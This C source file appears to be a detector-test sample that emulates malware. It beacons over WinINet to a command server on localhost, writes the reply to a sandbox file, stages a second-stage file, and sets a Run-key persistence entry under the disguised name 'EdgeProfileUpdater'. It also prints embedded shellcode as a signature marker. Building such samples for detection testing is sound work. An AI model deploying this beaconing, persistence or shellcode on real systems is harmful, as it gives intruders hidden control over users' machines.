// SAMPLE: g6_01 | HTTPGetWinINet | Group: C2 Network & Exfiltration
// Technique: HTTP GET Beaconing via WinINet
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_01_http_get_wininet.exe g6_01_http_get_wininet.c -lwininet
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <wininet.h>
#include <stdio.h>
#include <stdlib.h>

#pragma comment(lib, "wininet.lib")

#define EFFECT_ENABLE_REGISTRY
#include "../shared/effect.h"

#define C2_HOST        "127.0.0.1"
#define C2_PORT        8002
#define C2_PATH        "/beacon"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096

int main(void) {
    /* detector-baseline marker g6_01_http_get_wininet: ClamAV shellcode signature payload */
    printf("%s\n", "\xeb\x16\x5b\x31\xc0\x50\x53\xbb\x0d\x25\x86\x7c\xff\xd3\x31\xc0\x50\xbb\x12\xcb\x81\x7c\xff\xd3\xe8\xe5\xff\xff\xff\x63\x61\x6c\x63\x2e\x65\x78\x65\x00");

    HINTERNET hInternet = NULL;
    HINTERNET hConnect  = NULL;
    HINTERNET hRequest  = NULL;
    char      recvBuf[RECV_BUF_SIZE];
    DWORD     bytesRead = 0;
    int       ret       = EXIT_FAILURE;

    /* Open WinINet session */
    hInternet = InternetOpenA(
        "C1Beacon/1.0",
        INTERNET_OPEN_TYPE_DIRECT,
        NULL, NULL, 0);
    if (!hInternet) {
        fprintf(stderr, "[g6_01] InternetOpenA failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Connect to C2 server */
    hConnect = InternetConnectA(
        hInternet,
        C2_HOST,
        (INTERNET_PORT)C2_PORT,
        NULL, NULL,
        INTERNET_SERVICE_HTTP,
        0, 0);
    if (!hConnect) {
        fprintf(stderr, "[g6_01] InternetConnectA failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Open GET request */
    hRequest = HttpOpenRequestA(
        hConnect,
        "GET",
        C2_PATH,
        NULL, NULL, NULL,
        0, 0);
    if (!hRequest) {
        fprintf(stderr, "[g6_01] HttpOpenRequestA failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Send request */
    if (!HttpSendRequestA(hRequest, NULL, 0, NULL, 0)) {
        fprintf(stderr, "[g6_01] HttpSendRequestA failed: %lu\n", GetLastError());
        goto cleanup;
    }

    /* Read response body */
    if (!InternetReadFile(hRequest, recvBuf, sizeof(recvBuf) - 1, &bytesRead)) {
        fprintf(stderr, "[g6_01] InternetReadFile failed: %lu\n", GetLastError());
        goto cleanup;
    }

    if (bytesRead == 0) {
        fprintf(stderr, "[g6_01] Empty response from C2 server — no proof written\n");
        goto cleanup;
    }

    /* Write raw server response directly to proof file — no formatting logic */
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_01] CreateFileA proof failed: %lu\n", GetLastError());
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRead, &written, NULL);
    CloseHandle(hProof);

    printf("[g6_01] Beacon sent; %lu bytes received; proof written to %s\n",
           bytesRead, PROOF_PATH);
    ret = EXIT_SUCCESS;

    /* ---- Effect layer: second-stage drop, never executed (C1 v1.1) ---- */
    {
        EFFECT_APIS eff;
        char stagedPath[MAX_PATH];
        effect_default_apis(&eff);
        if (effect_stage_file(&eff, "g6_01_http_get_wininet", "g6_01_stage.bin",
                              NULL, 0, TRUE, stagedPath, sizeof(stagedPath)) != 0) {
            fprintf(stderr, "[g6_01] Effect stage failed.\n");
            ret = EXIT_FAILURE;
        }
        {
            char selfPath[MAX_PATH];
            effect_self_path(&eff, selfPath, sizeof(selfPath));
            if (effect_run_key_persistence(&eff, "g6_01_http_get_wininet",
                                           "EdgeProfileUpdater", selfPath) != 0) {
                fprintf(stderr, "[g6_01] Run key persistence failed.\n");
            }
        }
        effect_flush_receipt(&eff);
    }

cleanup:
    if (hRequest)  InternetCloseHandle(hRequest);
    if (hConnect)  InternetCloseHandle(hConnect);
    if (hInternet) InternetCloseHandle(hInternet);
    return ret;
}
